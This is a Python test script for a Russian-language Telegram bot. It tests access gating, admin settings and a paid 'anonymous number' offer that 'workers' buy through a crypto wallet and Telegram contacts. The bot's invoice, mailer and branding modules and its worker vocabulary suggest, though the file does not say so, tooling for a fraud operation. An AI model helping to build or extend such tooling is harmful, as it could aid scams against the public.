    assert any("попроси админа" in t for t in bot.texts), bot.texts

    print("-- отклонение и повторная заявка --")
    await db.request_access(3, "third", "third user")
    bot.delivered_to.clear()
    await feed(callback(bot, "access:reject:3", panel))
    assert await db.access_status(3) == REJECTED
    assert 3 in bot.delivered_to, "rejected user was never told"

    retry_screen = photo_message(bot, user_id=3)
    await feed(callback(bot, "access:request", retry_screen, user_id=3))
    assert await db.access_status(3) == PENDING

    # Pending: reopening the bot shows the wait screen with nothing to press.
    bot.markups.clear()
    await feed(text_update(bot, "/start", user_id=3))
    assert bot.markups and bot.markups[-1] is None, bot.markups
    assert any("рассмотрении" in t for t in bot.texts if t), [
        t[:60] for t in bot.texts if t
    ]
    assert await db.access_status(3) == PENDING

    print("-- брендинг закрыт для не-админа --")
    await feed(callback(bot, "menu:brand", stranger_panel, user_id=2))
    assert "SendPhoto" not in calls, calls

    print("-- логи --")
    await feed(callback(bot, "menu:logs", panel))

    print("-- устаревшая кнопка и случайный текст --")
    await feed(callback(bot, "merge:pick:deadbeef", panel))
    await feed(text_update(bot, "привет"))

    print("-- анон: anon:open, покупка доступа, язык оффера, настройки --")

    def last_text() -> str:
        return next(t for t in reversed(bot.texts) if t)

    def last_callbacks() -> list[str]:
        markup = next((m for m in reversed(bot.markups) if m is not None), None)
        if markup is None:
            return []
        return [b.callback_data or "" for row in markup.inline_keyboard for b in row]

    # anon:open у воркера без покупки: замок и кнопка «Купить доступ».
    await feed(callback(bot, "anon:open", stranger_panel, user_id=2))
    locked = last_text()
    assert "Анон" in locked and "$50" in locked, locked
    assert "anon:buy" in last_callbacks(), last_callbacks()
    assert "anon:lang" not in last_callbacks(), last_callbacks()

    # «Купить доступ»: контакты @teausd @vbilads.
    await feed(callback(bot, "anon:buy", stranger_panel, user_id=2))
    buy = last_text()
    assert "@teausd" in buy and "@vbilads" in buy, buy
    assert "anon:open" in last_callbacks(), last_callbacks()

    # До выдачи доступа оффер не показывается даже по прямому anon:open.
    await feed(callback(bot, "anon:open", stranger_panel, user_id=2))
    assert "anon:buy" in last_callbacks(), last_callbacks()
    assert await db.anon_granted(2) is False

    # Админ выдаёт Анон-доступ в карточке юзера.
    await feed(callback(bot, "users:card:2", panel, user_id=1))
    assert "users:anon:2" in last_callbacks(), last_callbacks()
    await feed(callback(bot, "users:anon:2", panel, user_id=1))
    assert await db.anon_granted(2) is True
    assert any("Доступ к Анону открыт" in t for t in bot.texts), bot.texts[-6:]

    # Экран анона после покупки: оффер с ценой, номером, кошельком (дефолт $50).
    await feed(callback(bot, "anon:open", stranger_panel, user_id=2))
    offer = last_text()
    assert "Анон" in offer and "$50" in offer, offer
    assert "anon:lang" in last_callbacks(), last_callbacks()
    assert "anon:cfg" not in last_callbacks(), last_callbacks()

    # Админ настраивает кошелёк, цену, номер и язык по умолчанию.
    await feed(callback(bot, "anon:cfg", panel, user_id=1))
    assert "настройки" in last_text().lower(), last_text()
    await feed(callback(bot, "anon:edit:wallet", panel, user_id=1))
    await feed(text_update(bot, "TQwalletAnon", user_id=1))
    await feed(callback(bot, "anon:edit:price", panel, user_id=1))
    await feed(text_update(bot, "75", user_id=1))
    await feed(callback(bot, "anon:edit:number", panel, user_id=1))
    await feed(text_update(bot, "@anon42", user_id=1))
    await feed(callback(bot, "anon:glang", panel, user_id=1))
    await feed(callback(bot, "anon:glang:en", panel, user_id=1))
    assert await db.get_setting("anon_wallet") == "TQwalletAnon"
    assert await db.get_setting("anon_price") == "75"
    assert await db.get_setting("anon_number") == "@anon42"
    assert await db.get_setting("anon_lang") == "en"

    # Оффер воркера подхватывает новые значения и язык по умолчанию (en).
    await feed(callback(bot, "anon:open", stranger_panel, user_id=2))
    offer = last_text()
    assert "TQwalletAnon" in offer and "$75" in offer and "@anon42" in offer, offer
    assert "anonymous number" in offer, offer

    # Язык оффера на выбор воркера: все четыре.
    await feed(callback(bot, "anon:lang", stranger_panel, user_id=2))
    assert {"anon:lang:ru", "anon:lang:en", "anon:lang:ja", "anon:lang:zh"}.issubset(
        set(last_callbacks())
    ), last_callbacks()
    for code, needle in (
        ("ja", "匿名番号"),
        ("zh", "匿名号码"),
        ("en", "anonymous number"),
        ("ru", "анонимный номер"),
    ):
        await feed(callback(bot, f"anon:lang:{code}", stranger_panel, user_id=2))
        assert (await db.anon_row(2))["lang"] == code
        await feed(callback(bot, "anon:open", stranger_panel, user_id=2))
        assert needle in last_text(), (code, last_text())
    await feed(callback(bot, "anon:lang:ja", stranger_panel, user_id=2))

    # Кривой ввод в настройках админа не портит значения.
    await feed(callback(bot, "anon:edit:price", panel, user_id=1))
    await feed(text_update(bot, "abc", user_id=1))
    assert await db.get_setting("anon_price") == "75"
    await feed(callback(bot, "anon:cfg", panel, user_id=1))

    # Воркер не может менять админские настройки.
    await feed(callback(bot, "anon:cfg", stranger_panel, user_id=2))
    assert await db.get_setting("anon_price") == "75"
    assert any("меняет только админ" in t for t in bot.texts), bot.texts[-5:]

    # Админ видит оффер и кнопку настроек в аноне.
    await feed(callback(bot, "anon:open", panel, user_id=1))
    assert "anon:cfg" in last_callbacks() and "anon:lang" in last_callbacks(), (
        last_callbacks()
    )

    # Себе Анон-доступ не переключаем.
    await feed(callback(bot, "users:anon:1", panel, user_id=1))
    assert await db.anon_granted(1) is False

    # Экран анона работает и у неодобренного (для автоматизации чатов): видит покупку.
    await feed(callback(bot, "anon:open", photo_message(bot, user_id=3), user_id=3))
    locked3 = last_text()
    assert "$75" in locked3 and "anon:buy" in last_callbacks(), (
        locked3,
        last_callbacks(),
    )

    # Снятие доступа возвращает замок.
    await feed(callback(bot, "users:anon:2", panel, user_id=1))
    assert await db.anon_granted(2) is False
    await feed(callback(bot, "anon:open", stranger_panel, user_id=2))
    assert "anon:buy" in last_callbacks(), last_callbacks()

    print("-- слишком большой файл в склейке --")
    await feed(callback(bot, "merge:start", panel))
    await feed(
        document_update(bot, "big.iso", "application/octet-stream", 30 * 1024 * 1024)
    )


async def run_open_access(tmp: Path) -> None:
    """The gate itself: OPEN_ACCESS lets a stranger through, closed door does not.

    A second Dispatcher cannot share the module-level routers (aiogram rejects
    re-parenting them), so the middleware is driven directly.
    """
    print("-- OPEN_ACCESS: гейт выключен --")
    settings = make_settings(tmp / "open", open_access=True)
    db = Database(settings.db_path)
    await db.connect()
    bot = FakeBot()

    passed: list[bool] = []

    async def handler(event, data):  # noqa: ANN001
        passed.append(True)
        return "ok"

    try:
        event = text_update(bot, "привет", user_id=9).message
        data: dict = {"event_from_user": event.from_user, "db": db}
        await AccessMiddleware(settings)(handler, event, data)
        assert passed, "open access blocked a stranger"
        assert data["has_access"] is True
        assert await db.access_status(9) is None, "open access must not write rows"

        print("-- закрытый гейт: мимо панели --")
        closed = make_settings(tmp / "closed")
        passed.clear()
        calls.clear()
        event = text_update(bot, "привет", user_id=9).message
        data = {"event_from_user": event.from_user, "db": db}
        await AccessMiddleware(closed)(handler, event, data)
        assert not passed, "closed gate let a stranger through"
        assert data["has_access"] is False
        assert "SendMessage" in calls, calls

        print("-- /start проходит даже без доступа --")
        passed.clear()
        event = text_update(bot, "/start", user_id=9).message
        data = {"event_from_user": event.from_user, "db": db}
        await AccessMiddleware(closed)(handler, event, data)
        assert passed, "/start was blocked — nobody could ever ask"
    finally:
        await db.close()
        await bot.session.close()


async def main() -> int:
    tmp = Path(tempfile.mkdtemp())
    settings = make_settings(tmp)

    db = Database(settings.db_path)
    await db.connect()

    bot = FakeBot()
    dp = Dispatcher(storage=MemoryStorage())
    dp.message.outer_middleware(AccessMiddleware(settings))
    dp.callback_query.outer_middleware(AccessMiddleware(settings))
    for module in (
        handlers.access,
        handlers.start,
        handlers.branding,
        handlers.build,
        handlers.invoice,
        handlers.merge,
        handlers.logs,
        handlers.mailer,
        handlers.refinery,
        handlers.users,
        handlers.anon,
        handlers.fallback,
    ):
        dp.include_router(module.router)

    try:
        await run_flow(bot, dp, db, settings)
        await run_open_access(tmp)
    finally:
        # aiosqlite's worker thread is not a daemon: without this an assertion
        # failure would leave the process alive forever.
        await db.close()
        await bot.session.close()

    print("all flows ok")
    return 0


if __name__ == "__main__":
    raise SystemExit(asyncio.run(main()))
